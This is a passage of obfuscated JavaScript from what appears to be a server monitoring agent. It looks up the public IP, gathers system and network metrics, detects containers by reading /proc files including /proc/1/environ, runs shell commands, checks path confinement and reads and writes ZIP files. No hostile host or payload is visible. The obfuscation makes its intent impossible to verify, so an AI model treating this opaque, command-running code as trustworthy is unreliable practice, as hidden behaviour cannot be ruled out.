    async [a0dc(0x103b)]() {
        const g2 = a0dc, a = {
                'cKWeJ': g2(0x335),
                'hxZlG': 'https://icanhazip.com',
                'XGCXh': g2(0x26c),
                'RnYaJ': g2(0x684),
                'YJSfV': g2(0x5f8)
            }, b = [
                a[g2(0x3d4)],
                a[g2(0xda7)],
                a['XGCXh'],
                g2(0xcd2),
                a[g2(0x520)],
                g2(0x511),
                a[g2(0xd83)]
            ];
        for (const d of b) {
            try {
                const f = await this[g2(0x1146)](d, 0x4);
                if (f && this['isValidIPv4'](f))
                    return f;
            } catch (g) {
                continue;
            }
        }
        const c = this[g2(0x808)]();
        if (c && this[g2(0x9df)](c))
            return c;
        return null;
    }
    [a0dc(0x10a4)]() {
        const g3 = a0dc, a = {
                'kxFnO': g3(0xdc5),
                'DMtdc': g3(0x1eb)
            }, b = a0p[g3(0xa86)]();
        for (const c of Object['keys'](b)) {
            for (const d of b[c]) {
                const f = d['family'] === a[g3(0x33d)] || d[g3(0xb1f)] === 0x6;
                if (f && !d['internal']) {
                    if (!d[g3(0x2a2)]['toLowerCase']()[g3(0x1071)](a[g3(0x4ce)]))
                        return d[g3(0x2a2)];
                }
            }
        }
        return null;
    }
    async ['getPublicIpV6']() {
        const g4 = a0dc, a = {
                'xkCEO': g4(0xdad),
                'EaCSm': 'https://icanhazip.com'
            }, b = this[g4(0x10a4)]();
        if (b && this[g4(0x1b5)](b))
            return b;
        const c = [
            a[g4(0x8fb)],
            a['EaCSm'],
            g4(0xa83)
        ];
        for (const d of c) {
            try {
                const f = await this[g4(0x1146)](d, 0x6);
                if (f && this[g4(0x1b5)](f))
                    return f;
            } catch (g) {
                a0S['debug'](g4(0x60a)[g4(0x10da)](d, g4(0x5a3))['concat'](g[g4(0x163)]));
                continue;
            }
        }
        return null;
    }
    async [a0dc(0x1146)](a, b = 0x0) {
        const g5 = a0dc, c = {
                'vQtwu': function (d, f) {
                    return d !== f;
                },
                'DJHLR': function (d, f) {
                    return d(f);
                },
                'UgPaO': g5(0xb72),
                'dpwzK': 'end',
                'yKohS': function (d, f) {
                    return d(f);
                },
                'FwmZO': g5(0x797),
                'RBQwd': function (d, f) {
                    return d(f);
                },
                'GnaTg': g5(0xdfd),
                'mpVLX': g5(0xfa4),
                'tzKpE': g5(0x384)
            };
        return new Promise((d, f) => {
            const g7 = g5, g = {
                    'KJwxZ': function (k, l) {
                        const g6 = a0b;
                        return c[g6(0x3f2)](k, l);
                    },
                    'RSxFv': c[g7(0xd13)]
                }, h = c['RBQwd'](require, c[g7(0x4f8)]), i = {
                    'timeout': 0x1388,
                    'family': b,
                    'headers': { 'Accept': c[g7(0xe3f)] }
                }, j = h[g7(0x951)](a, i, k => {
                    const g8 = g7;
                    let l = '';
                    if (c[g8(0xec5)](k['statusCode'], 0xc8)) {
                        c['DJHLR'](f, new Error('HTTP\x20'[g8(0x10da)](k[g8(0x52a)])));
                        return;
                    }
                    k['on'](c[g8(0xdaf)], m => l += m), k['on'](c[g8(0x85c)], () => d(l[g8(0xa4d)]()));
                });
            j['on'](c[g7(0xe9b)], f), j[g7(0x96f)](0x1388, () => {
                const g9 = g7;
                j[g9(0x1df)](), g['KJwxZ'](f, new Error(g[g9(0xe72)]));
            });
        });
    }
    [a0dc(0x9df)](a) {
        const ga = a0dc;
        return /^(\d{1,3}\.){3}\d{1,3}$/[ga(0x367)](a);
    }
    [a0dc(0x1b5)](a) {
        const gb = a0dc;
        if (!/^[0-9a-fA-F:]+$/[gb(0x367)](a) || !a[gb(0xc15)](':'))
            return ![];
        const b = a[gb(0x136)](':')[0x0];
        return /^[23][0-9a-fA-F]{3}$/[gb(0x367)](b);
    }
    async ['getRealtimeInfo']() {
        const gc = a0dc, a = {
                'xMZOw': function (m, n) {
                    return m / n;
                },
                'QupSE': function (m, n) {
                    return m - n;
                },
                'qeguJ': function (m, n) {
                    return m - n;
                },
                'weQSP': function (m, n) {
                    return m - n;
                },
                'RXkue': function (m, n) {
                    return m / n;
                },
                'HVOwb': function (m, n) {
                    return m * n;
                },
                'bYbZl': function (m, n) {
                    return m / n;
                },
                'NDvOm': function (m, n) {
                    return m / n;
                }
            }, [b, c, d, f] = await Promise['all']([
                a0u[gc(0x85a)](),
                a0u['mem'](),
                a0u[gc(0x1b1)](),
                a0u[gc(0x85a)]()
            ]), g = d[0x0] || {
                'tx_bytes': 0x0,
                'rx_bytes': 0x0
            }, h = a[gc(0x93a)](Date['now'](), 0x3e8), i = a[gc(0x588)](h, this[gc(0xb38)]), j = a[gc(0xaf4)](g['tx_bytes'], this[gc(0x6ca)]['tx']), k = a['weQSP'](g[gc(0x862)], this[gc(0x6ca)]['rx']);
        this[gc(0xbae)] += j, this['totalNetworkDown'] += k, this[gc(0x6ca)] = {
            'tx': g[gc(0x172)],
            'rx': g[gc(0x862)]
        }, this['lastNetworkTime'] = h;
        const l = await a0u['processes']();
        return {
            'cpu': { 'usage': Math[gc(0x1013)](b['currentLoad']) },
            'ram': {
                'total': c[gc(0xd0b)],
                'used': c[gc(0xa43)]
            },
            'swap': {
                'total': c[gc(0xf13)],
                'used': c[gc(0xa2b)]
            },
            'load': {
                'load1': a['RXkue'](Math['round'](a[gc(0xc4c)](f[gc(0xa8f)], 0x64)), 0x64),
                'load5': Math[gc(0x1013)](a[gc(0xc4c)](f[gc(0xa8f)], 0x64)) / 0x64,
                'load15': Math[gc(0x1013)](a[gc(0xc4c)](f['avgLoad'], 0x64)) / 0x64
            },
            'disk': await this[gc(0xbe2)](),
            'network': {
                'up': Math[gc(0x1013)](a[gc(0x514)](j, i)),
                'down': Math[gc(0x1013)](a[gc(0x273)](k, i)),
                'totalUp': this[gc(0xbae)],
                'totalDown': this[gc(0xe23)]
            },
            'connections': await this[gc(0xa4f)](),
            'uptime': a0p[gc(0x3a8)](),
            'process': l?.['all'] || 0x0,
            'message': ''
        };
    }
    async ['_getVirtualization']() {
        const gd = a0dc, a = {
                'gVEYY': gd(0x1176),
                'eyQur': gd(0x88b),
                'lusGu': gd(0x6eb),
                'QvElI': gd(0x803),
                'KbfIS': gd(0x990),
                'oBLTk': 'utf8',
                'aNrWx': 'docker',
                'ABJWo': gd(0x8dd),
                'AfroF': gd(0xa17),
                'Xgmts': 'Kubernetes',
                'nOYkR': gd(0xd64),
                'Wergw': 'LXC',
                'nPRUN': gd(0x49a),
                'aEsCc': gd(0x947),
                'BdBza': gd(0x2dc),
                'jOkWc': gd(0x74d),
                'YxZXh': '/proc/1/environ',
                'HnJsZ': gd(0x51c),
                'ezDvV': gd(0xb73),
                'Bokcg': gd(0x530),
                'RDubd': gd(0x901)
            };
        try {
            if (a0l[gd(0xe5d)](a[gd(0xf23)]))
                return a[gd(0xfb6)];
            if (a0l[gd(0xe5d)](a['lusGu']))
                return a[gd(0x2f2)];
            if (a0l[gd(0xe5d)](a[gd(0x1ef)])) {
                const b = a0l['readFileSync'](gd(0x990), a[gd(0xf4f)])[gd(0x9f4)]();
                if (b[gd(0xc15)](a[gd(0x61f)]) || b[gd(0xc15)](a[gd(0x7ea)]))
                    return a[gd(0xfb6)];
                else {
                    if (b['includes'](a[gd(0xe4d)]))
                        return a['Xgmts'];
                    else {
                        if (b[gd(0xc15)](a[gd(0x56f)]))
                            return a['Wergw'];
                    }
                }
            }
            if (a0l['existsSync'](a[gd(0x317)])) {
                const c = a0l[gd(0x1023)](gd(0x49a), a[gd(0xf4f)]);
                if (c[gd(0xc15)](a[gd(0xafb)]) || c[gd(0xc15)]('workdir=/var/lib/docker'))
                    return a[gd(0xfb6)];
                else {
                    if (c[gd(0xc15)](a[gd(0x567)]) || c[gd(0xc15)](a[gd(0x1e0)]))
                        return a['Xgmts'];
                }
            }
            if (a0l[gd(0xe5d)](a[gd(0xffc)])) {
                const d = a0l[gd(0x1023)](a['YxZXh'], a['oBLTk']);
                if (d[gd(0xc15)](a[gd(0x297)]))
                    return a[gd(0x102a)];
            }
            if (a0l[gd(0xe5d)](a['ezDvV'])) {
                const f = a0l[gd(0x1023)]('/proc/cpuinfo', a[gd(0xf4f)]);
                if (f[gd(0xc15)](a[gd(0x7c6)]) || f[gd(0xc15)]('KVM'))
                    return a[gd(0x7c6)];
            }
        } catch (g) {
        }
        return a['RDubd'];
    }
    async [a0dc(0xbe2)]() {
        const ge = a0dc, a = {
                'jLdyV': 'tmpfs',
                'jRlFA': function (b, c) {
                    return b !== c;
                },
                'XHyCY': 'overlay',
                'LHXDq': ge(0x1191)
            };
        try {
            const b = await a0u[ge(0x2bd)](), c = b[ge(0x111e)](g => {
                    const gf = ge;
                    return g[gf(0x435)] > 0x0 && g[gf(0x143)] !== a['jLdyV'] && a[gf(0x1e8)](g['type'], a[gf(0xb23)]) && g['fs'][gf(0x1071)](a['LHXDq']);
                }), d = c['reduce']((g, h) => g + h['size'], 0x0), f = c[ge(0x1039)]((g, h) => g + h[ge(0xa06)], 0x0);
            return {
                'total': d,
                'used': f
            };
        } catch {
            return {
                'total': 0x0,
                'used': 0x0
            };
        }
    }
    async ['_getConnections']() {
        const gg = a0dc;
        try {
            const a = await a0u['networkConnections'](), b = a[gg(0x111e)](d => d[gg(0x7e4)] === gg(0x6fe))[gg(0x77b)], c = a['filter'](d => d[gg(0x7e4)] === gg(0x5ff))[gg(0x77b)];
            return {
                'tcp': b,
                'udp': c
            };
        } catch {
            return {
                'tcp': 0x0,
                'udp': 0x0
            };
        }
    }
}
class a0aT {
    static async ['execute'](a, b = {}) {
        const gh = a0dc, c = {
                'UNuVA': function (d, f) {
                    return d - f;
                },
                'lxeWl': function (d, f) {
                    return d || f;
                },
                'Zmybz': function (d, f) {
                    return d === f;
                },
                'TAsSv': gh(0xf58),
                'PJIIY': function (d, f, g, h) {
                    return d(f, g, h);
                },
                'xVRvf': function (d, f) {
                    return d * f;
                },
                'FKYYz': function (d, f) {
                    return d * f;
                },
                'VEHtL': function (d, f) {
                    return d * f;
                }
            }, {
                cwd: cwd = process[gh(0x96d)](),
                env: env = {},
                timeout: timeout = a0aH[gh(0x35f)]
            } = b;
        return new Promise(d => {
            const gi = gh, f = Date[gi(0x50d)](), g = c[gi(0xf1c)](a0r, a, {
                    'cwd': cwd,
                    'env': {
                        ...process.env,
                        ...env
                    },
                    'timeout': c[gi(0x216)](timeout, 0x3e8),
                    'maxBuffer': c[gi(0x4c5)](c[gi(0x253)](0xa, 0x400), 0x400)
                }, (h, i, j) => {
                    const gj = gi, k = c[gj(0xf4b)](Date[gj(0x50d)](), f), l = h && h[gj(0x1106)] && h[gj(0x7dc)];
                    let m = c['lxeWl'](i, '');
                    if (j)
                        m += j;
                    let n = 0x0;
                    if (h) {
                        if (l)
                            n = 0x7c;
                        else
                            c[gj(0xae6)](typeof h['code'], c['TAsSv']) ? n = h[gj(0x975)] : n = -0x1;
                    }
                    d({
                        'result': m,
                        'exitcode': n,
                        'timeout': l,
                        'cmd': a
                    });
                });
        });
    }
}
function a0aU(a) {
    const gk = a0dc, b = {
            'WLxoN': function (c, d) {
                return c !== d;
            },
            'oGQXR': gk(0x565),
            'lYkgv': function (c, d) {
                return c !== d;
            },
            'oAHDA': gk(0x2b6),
            'iWLsj': function (c, d) {
                return c === d;
            }
        };
    try {
        const c = a0l[gk(0xc82)]['native'](a0o[gk(0x7b6)](a0aH['FILE_ROOT'])), d = a0o[gk(0x7b6)](a);
        let f = d;
        while (!![]) {
            try {
                a0l[gk(0xf44)](f);
                break;
            } catch (j) {
                if (b[gk(0x111a)](j[gk(0x975)], b[gk(0x1022)]) && b[gk(0x49f)](j[gk(0x975)], b['oAHDA']))
                    throw j;
                const k = a0o[gk(0xf24)](f);
                if (b['iWLsj'](k, f))
                    return ![];
                f = k;
            }
        }
        const g = a0l[gk(0xc82)][gk(0xaf2)](f), h = a0o[gk(0x6a0)](c, g);
        if (h[gk(0x1071)]('..') || a0o[gk(0xcf3)](h))
            return ![];
        const i = a0o['relative'](f, d);
        if (i && (i[gk(0x1071)]('..') || a0o[gk(0xcf3)](i)))
            return ![];
        return !![];
    } catch (l) {
        return ![];
    }
}
class a0aV {
    static [a0dc(0x672)] = 0x4e20;
    static ['ZIP_MAX_TOTAL_BYTES'] = 0x200 * 0x400 * 0x400;
    static [a0dc(0x794)] = 0x1f4;
    static [a0dc(0x2d0)] = null;
    static ['_crc32'](a) {
        const gl = a0dc, b = {
                'xxUbs': function (g, h) {
                    return g < h;
                },
                'hViME': function (g, h) {
                    return g < h;
                },
                'kQmHs': function (g, h) {
                    return g & h;
                },
                'WCSdR': function (g, h) {
                    return g >>> h;
                },
                'qERuG': function (g, h) {
                    return g < h;
                },
                'CfOCn': function (g, h) {
                    return g >>> h;
                },
                'xCjLR': function (g, h) {
                    return g & h;
                },
                'VRHoy': function (g, h) {
                    return g >>> h;
                },
                'ugzSC': function (g, h) {
                    return g ^ h;
                }
            };
        if (!a0aV[gl(0x2d0)]) {
            const g = new Int32Array(0x100);
            for (let h = 0x0; b['xxUbs'](h, 0x100); h++) {
                let j = h;
                for (let l = 0x0; b['hViME'](l, 0x8); l++)
                    j = b[gl(0x129)](j, 0x1) ? 0xedb88320 ^ j >>> 0x1 : b['WCSdR'](j, 0x1);
                g[h] = j;
            }
            a0aV[gl(0x2d0)] = g;
        }
        const d = a0aV[gl(0x2d0)];
        let f = -0x1;
        for (let m = 0x0; b[gl(0x8d1)](m, a[gl(0x77b)]); m++)
            f = b[gl(0xca3)](f, 0x8) ^ d[b[gl(0x111d)](f ^ a[m], 0xff)];
        return b[gl(0x839)](b['ugzSC'](f, -0x1), 0x0);
    }
    static ['_dosDateTime'](a) {
        const gm = a0dc, b = {
                'BQFtW': function (g, h) {
                    return g & h;
                },
                'GhoTB': function (g, h) {
                    return g | h;
                },
                'LRVed': function (g, h) {
                    return g << h;
                },
                'crGFl': function (g, h) {
                    return g >> h;
                },
                'GHgdF': function (g, h) {
                    return g << h;
                },
                'ODgAF': function (g, h) {
                    return g - h;
                },
                'UlPuD': function (g, h) {
                    return g + h;
                }
            }, c = b[gm(0xef)](b['GhoTB'](b[gm(0x1092)](b[gm(0x3dd)](a[gm(0x5b7)](), 0xb), b['LRVed'](a[gm(0xfc9)](), 0x5)), b[gm(0xf17)](a[gm(0x6b0)](), 0x1)), 0xffff), f = b[gm(0xef)](b[gm(0x1092)](b[gm(0x1092)](b[gm(0xdd6)](b[gm(0xf46)](a[gm(0x906)](), 0x7bc), 0x9), b[gm(0xdd6)](b[gm(0xa9f)](a[gm(0x5d0)](), 0x1), 0x5)), a[gm(0x78e)]()), 0xffff);
        return {
            'time': c,
            'date': f
        };
    }
    static ['openWriter'](a) {
        const gn = a0dc, b = {
                'zkYAV': function (i, j) {
                    return i < j;
                },
                'QGdXP': function (i, j) {
                    return i >= j;
                },
                'KercB': function (i, j) {
                    return i(j);
                },
                'NABaw': function (i, j) {
                    return i(j);
                },
                'umnDJ': function (i, j) {
                    return i + j;
                },
                'jJmij': function (i, j) {
                    return i(j);
                },
                'MeTtA': function (i, j) {
                    return i(j);
                }
            }, c = a0l[gn(0x10b)](a, 'w'), d = [];
        let f = 0x0, g = 0x0;
        const h = i => {
            const go = gn;
            let j = 0x0;
            while (b['zkYAV'](j, i[go(0x77b)]))
                j += a0l[go(0x7dd)](c, i, j, i['length'] - j);
        };
        return {
            'add'(i, j, k, l = ![]) {
                const gp = gn;
                if (b[gp(0xa2f)](g, a0aV[gp(0x672)]))
                    return ![];
                const m = Buffer[gp(0x877)](i, gp(0xe27));
                j = j || Buffer[gp(0xd72)](0x0);
                const n = l ? 0x0 : a0aV[gp(0x328)](j);
                let o = 0x0, p = j;
                if (!l && j['length'] > 0x0) {
                    const u = a0n[gp(0x639)](j, { 'level': 0x6 });
                    b['zkYAV'](u[gp(0x77b)], j['length']) && (o = 0x8, p = u);
                }
                const {
                        time: q,
                        date: r
                    } = a0aV[gp(0x540)](k || new Date()), s = Buffer[gp(0xd72)](0x1e);
                s['writeUInt32LE'](0x4034b50, 0x0), s[gp(0x59f)](0x14, 0x4), s[gp(0x59f)](0x800, 0x6), s[gp(0x59f)](o, 0x8), s[gp(0x59f)](q, 0xa), s[gp(0x59f)](r, 0xc), s[gp(0x8d9)](n, 0xe), s[gp(0x8d9)](p['length'], 0x12), s[gp(0x8d9)](j[gp(0x77b)], 0x16), s[gp(0x59f)](m['length'], 0x1a), s['writeUInt16LE'](0x0, 0x1c), h(s), b[gp(0xb76)](h, m), b[gp(0x79f)](h, p);
                const t = Buffer[gp(0xd72)](0x2e);
                return t[gp(0x8d9)](0x2014b50, 0x0), t['writeUInt16LE'](0x14, 0x4), t[gp(0x59f)](0x14, 0x6), t[gp(0x59f)](0x800, 0x8), t[gp(0x59f)](o, 0xa), t[gp(0x59f)](q, 0xc), t[gp(0x59f)](r, 0xe), t[gp(0x8d9)](n, 0x10), t[gp(0x8d9)](p['length'], 0x14), t['writeUInt32LE'](j[gp(0x77b)], 0x18), t[gp(0x59f)](m[gp(0x77b)], 0x1c), t['writeUInt16LE'](0x0, 0x1e), t[gp(0x59f)](0x0, 0x20), t['writeUInt16LE'](0x0, 0x22), t[gp(0x59f)](0x0, 0x24), t['writeUInt32LE'](l ? 0x10 : 0x0, 0x26), t[gp(0x8d9)](f, 0x2a), d[gp(0x685)](t, m), f += b[gp(0x86d)](0x1e + m[gp(0x77b)], p[gp(0x77b)]), g++, !![];
            },
            'close'() {
                const gq = gn;
                let i;
                try {
                    const j = Buffer[gq(0x10da)](d), k = Buffer[gq(0xd72)](0x16);
                    k['writeUInt32LE'](0x6054b50, 0x0), k[gq(0x59f)](0x0, 0x4), k[gq(0x59f)](0x0, 0x6), k[gq(0x59f)](g, 0x8), k['writeUInt16LE'](g, 0xa), k['writeUInt32LE'](j['length'], 0xc), k[gq(0x8d9)](f, 0x10), k[gq(0x59f)](0x0, 0x14), b[gq(0x108d)](h, j), b[gq(0x131)](h, k);
                } catch (l) {
                    i = l;
                }
                try {
                    a0l[gq(0xc2)](c);
                } catch (m) {
                    if (!i)
                        throw m;
                }
                if (i)
                    throw i;
                return g;
            }
        };
    }
    static [a0dc(0x29e)](a) {
        const gr = a0dc, b = {
                'bvFZk': function (n, o) {
                    return n - o;
                },
                'fbxii': function (n, o) {
                    return n - o;
                },
                'nVIjZ': function (n, o) {
                    return n >= o;
                },
                'dAFZu': function (n, o) {
                    return n < o;
                },
                'bsavj': gr(0x101c),
                'WRoce': function (n, o) {
                    return n + o;
                },
                'UMJDW': function (n, o) {
                    return n <= o;
                },
                'CrcAZ': function (n, o) {
                    return n !== o;
                },
                'dAYQI': function (n, o) {
                    return n + o;
                },
                'bdVRf': function (n, o) {
                    return n + o;
                },
                'givJG': gr(0xe27),
                'Vanpm': function (n, o) {
                    return n !== o;
                },
                'qNiWq': function (n, o) {
                    return n & o;
                },
                'yAlej': function (n, o) {
                    return n === o;
                },
                'wQQcC': function (n, o) {
                    return n <= o;
                },
                'AKBKX': function (n, o) {
                    return n + o;
                },
                'JXiqx': function (n, o) {
                    return n + o;
                },
                'ZVXXt': function (n, o) {
                    return n <= o;
                }
            }, c = a0l[gr(0x1023)](a);
        let d = -0x1;
        const f = Math[gr(0xab7)](0x0, b[gr(0xdb5)](c[gr(0x77b)], 0xffff + 0x16));
        for (let n = b[gr(0x397)](c[gr(0x77b)], 0x16); b[gr(0x40a)](n, f); n--) {
            if (c['readUInt32LE'](n) === 0x6054b50) {
                d = n;
                break;
            }
        }
        if (b[gr(0xf31)](d, 0x0))
            throw new Error(b[gr(0xb41)]);
        const g = c[gr(0xc1e)](b[gr(0x2f4)](d, 0xa)), h = c[gr(0xc0)](b[gr(0x2f4)](d, 0xc)), j = c[gr(0xc0)](d + 0x10), k = [];
        let l = j;
        const m = b[gr(0x2f4)](j, h);
        for (let o = 0x0; b['dAFZu'](o, g) && b[gr(0xd68)](b[gr(0x2f4)](l, 0x2e), m); o++) {
            if (b[gr(0x849)](c[gr(0xc0)](l), 0x2014b50))
                break;
            const q = c[gr(0xc1e)](l + 0x8), r = c['readUInt16LE'](b['WRoce'](l, 0xa)), s = c[gr(0xc0)](l + 0x10), t = c[gr(0xc0)](b[gr(0x2f4)](l, 0x14)), u = c[gr(0xc0)](b[gr(0xf47)](l, 0x18)), v = c[gr(0xc1e)](b[gr(0xf47)](l, 0x1c)), w = c[gr(0xc1e)](l + 0x1e), x = c[gr(0xc1e)](b['dAYQI'](l, 0x20)), y = c[gr(0xc0)](b[gr(0x10bf)](l, 0x26)), z = c[gr(0xc0)](b['bdVRf'](l, 0x2a)), A = c[gr(0xb3a)](l + 0x2e, l + 0x2e + v)[gr(0x1165)](b[gr(0x28b)]);
            l += b['WRoce'](b[gr(0x10bf)](b[gr(0xf47)](0x2e, v), w), x);
            const B = {
                'name': A,
                'isDir': A[gr(0x7f9)]('/') || b[gr(0xb1)](y & 0x10, 0x0),
                'method': r,
                'crc': s,
                'size': u,
                'compressedSize': t,
                'encrypted': b[gr(0x439)](q, 0x1) !== 0x0,
                'zip64': b['yAlej'](t, 0xffffffff) || b[gr(0x2b5)](u, 0xffffffff) || b[gr(0x2b5)](z, 0xffffffff),
                'data': null
            };
            if (!B[gr(0x872)] && !B[gr(0xde9)] && !B['zip64']) {
                if (b[gr(0x3d9)](z + 0x1e, c[gr(0x77b)]) && c[gr(0xc0)](z) === 0x4034b50) {
                    const C = c[gr(0xc1e)](b[gr(0xf47)](z, 0x1a)), D = c[gr(0xc1e)](z + 0x1c), E = b[gr(0xa47)](b['JXiqx'](z, 0x1e), C) + D;
                    b[gr(0xc14)](E + t, c[gr(0x77b)]) && (B[gr(0xb72)] = c[gr(0xb3a)](E, E + t));
                }
            }
            k['push'](B);
        }
        return k;
    }
    static [a0dc(0x66e)](a) {
        const gs = a0dc, b = {
                'sAFNx': function (c, d) {
                    return c === d;
                }
            };
        if (b[gs(0x5e8)](a['method'], 0x0))
            return a[gs(0xb72)];
        if (a[gs(0xbf0)] === 0x8)
            return a0n['inflateRawSync'](a[gs(0xb72)], { 'maxOutputLength': a0aV[gs(0xc47)] + 0x1 });
        throw new Error(gs(0x81e)[gs(0x10da)](a[gs(0xbf0)]));
    }
}
function a0aW(a) {
    const gt = a0dc, b = {
            'mAYbc': gt(0x10fb),
            'oLCkZ': gt(0x44b),
            'TcQmD': 'EPERM',
            'ibdSc': 'permission_denied',
            'eKOTY': gt(0x2b6),
            'xBkge': gt(0xcfe),
            'DbVBm': gt(0x5d1),
            'daREP': gt(0x565),
            'sWrkq': gt(0x868),
            'melCw': 'ENOSPC',
            'XgkiE': 'unknown'
        };
    switch (a && a['code']) {
    case b['mAYbc']:
        return b['oLCkZ'];
    case 'EACCES':
    case b[gt(0x7b3)]:
        return b[gt(0x651)];
    case b[gt(0xf26)]:
        return gt(0xc95);
    case b[gt(0x798)]:
        return b[gt(0x813)];
    case b[gt(0x38c)]:
        return b[gt(0xf04)];
    case b['melCw']:
        return 'no_space';
    default:
        return b['XgkiE'];
    }
}
class a0aX extends Error {
    constructor(a, b = 0x1f4, c) {
        const gu = a0dc, d = {
                'qipUk': function (f, g) {
                    return f(g);
                }
            };
        super(a, c ? { 'cause': c } : undefined), this[gu(0xe84)] = b, this[gu(0x593)] = d[gu(0xd1)](a0aW, c || this);
    }
}
class a0aY {
    static [a0dc(0x283)](a) {
        const gv = a0dc, b = {
                'cLeCi': function (k, l) {
                    return k - l;
                },
                'qfstB': gv(0x384),
                'NAXJj': 'No\x20operations\x20requested',
                'SfTCE': function (k, l) {
                    return k === l;
                },
                'szBfQ': function (k, l) {
                    return k > l;
                }
            }, c = Array[gv(0xb1a)](a) ? a : [], d = c[gv(0x77b)], f = c[gv(0x111e)](k => k && k[gv(0xe84)] === 'ok')['length'], g = b[gv(0xb43)](d, f);
        let h = 'ok', i = '';
        if (d === 0x0)
            h = b[gv(0x9e2)], i = b['NAXJj'];
        else {
            if (b[gv(0x2c8)](f, 0x0))
                h = b[gv(0x9e2)], i = gv(0xca0)[gv(0x10da)](d, gv(0x3aa));
            else
                b[gv(0x368)](g, 0x0) && (h = gv(0x657), i = ''[gv(0x10da)](g, gv(0x95e))[gv(0x10da)](d, gv(0x3aa)));
        }
        const j = {
            'status': h,
            'total': d,
            'success': f,
            'results': c
        };
        if (i)
            j['message'] = i;
        return j;
    }
    static [a0dc(0x566)](a, b) {
        const gw = a0dc, c = {
                'QtRfp': function (j, k) {
                    return j == k;
                },
                'AHhKE': function (j, k) {
                    return j(k);
                },
                'Rjgxj': 'utf8',
                'AaDZw': function (j, k) {
                    return j < k;
                },
                'dQEPu': function (j, k) {
                    return j === k;
                },
                'JEdlU': function (j, k) {
                    return j + k;
                },
                'KOmxI': function (j, k) {
                    return j !== k;
                },
                'zXnlR': function (j, k) {
                    return j <= k;
                }
            };
        if (a == null || c[gw(0xf16)](b, null))
            return undefined;
        const d = a0o['posix'][gw(0xb30)](c[gw(0x9dd)](String, a));
        if (!a0o[gw(0xe57)][gw(0xcf3)](d))
            return undefined;
        const f = Buffer[gw(0x4ae)](b) ? b['toString'](c[gw(0xef1)]) : c[gw(0x9dd)](String, b), g = {
                '040': '\x20',
                '011': '\x09',
                '012': '\x0a',
                '134': '\x5c'
            };
        let h = -0x1, i;
        for (const j of f[gw(0x136)](/\r?\n/)) {
            const k = j[gw(0xa4d)]()[gw(0x136)](/\s+/);
            if (c[gw(0x8ab)](k['length'], 0x6) || !k[0x4])
                continue;
            const l = k[0x4][gw(0xe3b)](/\\(040|011|012|134)/g, (o, p) => g[p]), m = a0o[gw(0xe57)]['normalize'](l);
            if (!a0o[gw(0xe57)][gw(0xcf3)](m))
                continue;
            const n = c[gw(0xccd)](m, '/') ? '/' : c[gw(0x5af)](m['replace'](/\/+$/, ''), '/');
            if (c[gw(0x1d2)](d, m) && !d[gw(0x1071)](n))
                continue;
            if (c['zXnlR'](m[gw(0x77b)], h))
                continue;
            i = k[0x5][gw(0x136)](',')[gw(0xc15)]('ro'), h = m[gw(0x77b)];
        }
        return i;
    }
    static async [a0dc(0x991)](a, b = ![]) {
        const gx = a0dc, c = {
                'nvDek': 'directory',
                'zisMT': gx(0x1fc),
                'VaSrd': function (h, i) {
                    return h & i;
                },
                'iOSTw': function (h, i) {
                    return h(i);
                },
                'kUsxr': function (h, i) {
                    return h || i;
                },
                'wlxMU': function (h, i) {
                    return h(i);
                },
                'OyzHN': gx(0x3c3),
                'vyzxC': 'Path\x20not\x20found'
            }, d = a0o[gx(0x7b6)](a0aH[gx(0x5c0)], c[gx(0xb1e)](a, '.'));
        if (!c[gx(0x3ff)](a0aU, d))
            throw new Error(c['OyzHN']);
        if (!a0l['existsSync'](d))
            throw new Error(c[gx(0x1142)]);
        const f = [], g = h => {
                const gy = gx, i = a0l['readdirSync'](h);
                for (const j of i) {
                    const k = a0o[gy(0x801)](h, j), l = a0l['statSync'](k), m = new a0a0();
                    m[gy(0xb27)] = j, m[gy(0xd60)] = a0o[gy(0x6a0)](a0aH[gy(0x5c0)], k), m['type'] = l[gy(0x9fe)]() ? c['nvDek'] : c['zisMT'], m[gy(0x435)] = l['size'], m[gy(0xe95)] = l[gy(0xe95)][gy(0x82f)](), m[gy(0x415)] = this['_formatMode'](l[gy(0x415)], l[gy(0x9fe)]()), m[gy(0xbdc)] = '0o'[gy(0x10da)](c['VaSrd'](l[gy(0x415)], 0x1ff)[gy(0x1165)](0x8)), m[gy(0x1e2)] = ''[gy(0x10da)](l[gy(0xaf1)], ':')[gy(0x10da)](l['gid']), f[gy(0x685)](m), b && l['isDirectory']() && c[gy(0xf59)](g, k);
                }
            };
        return c[gx(0xf59)](g, d), f;
    }
    static async [a0dc(0xd41)](a) {
        const gz = a0dc, b = {
                'JPRYS': function (f, g) {
                    return f === g;
                },
                'jdvKF': gz(0xb93),
                'iQZrx': gz(0x49a),
                'aDOrW': 'utf8',
                'AqEKy': function (f, g) {
                    return f(g);
                },
                'LLzjd': function (f, g) {
                    return f & g;
                },
                'FiOMQ': gz(0x2f1),
                'vGWqH': gz(0x1fc),
                'buyED': function (f, g) {
                    return f !== g;
                }
            }, c = [];
        let d = null;
        if (b[gz(0xbe1)](process[gz(0x354)], b[gz(0x39f)]))
            try {
                d = a0l['readFileSync'](b['iQZrx'], b[gz(0x6ba)]);
            } catch (f) {
            }
        for (const g of a) {
            const h = a0o[gz(0x7b6)](a0aH[gz(0x5c0)], g);
            if (!b[gz(0xd14)](a0aU, h))
                continue;
            try {
                const i = a0l[gz(0x208)](h), j = this[gz(0x226)](h, a0l[gz(0xa72)][gz(0x55c)]), k = this['_checkAccess'](h, a0l['constants'][gz(0xb19)]), l = this[gz(0x226)](h, a0l['constants'][gz(0x563)]), m = new a0a1();
                m[gz(0xd60)] = a0o[gz(0x6a0)](a0aH[gz(0x5c0)], h), m[gz(0xb27)] = a0o[gz(0x198)](h), m[gz(0x415)] = this[gz(0x121)](i[gz(0x415)], i[gz(0x9fe)]()), m['mode_octal'] = '0o'[gz(0x10da)](b['LLzjd'](i['mode'], 0x1ff)[gz(0x1165)](0x8)), m[gz(0x143)] = i[gz(0x9fe)]() ? b[gz(0xbb8)] : b[gz(0xa44)], m[gz(0x240)] = j, m[gz(0x115f)] = k, m[gz(0x1ab)] = l;
                if (b[gz(0xa60)](d, null)) {
                    let n;
                    try {
                        n = a0l['realpathSync']['native'](h);
                    } catch (o) {
                    }
                    if (n) {
                        const p = this['_mountReadOnlyFromMountInfo'](n, d);
                        if (p !== undefined)
                            m[gz(0x1118)] = p;
                    }
                }
                c[gz(0x685)](m);
            } catch (q) {
            }
        }
        return c;
    }
    static ['_checkAccess'](a, b) {
        const gA = a0dc;
        try {
            return a0l[gA(0xb8)](a, b), !![];
        } catch {
            return ![];
        }
    }
    static [a0dc(0x5fa)](a) {
        const gB = a0dc, b = {
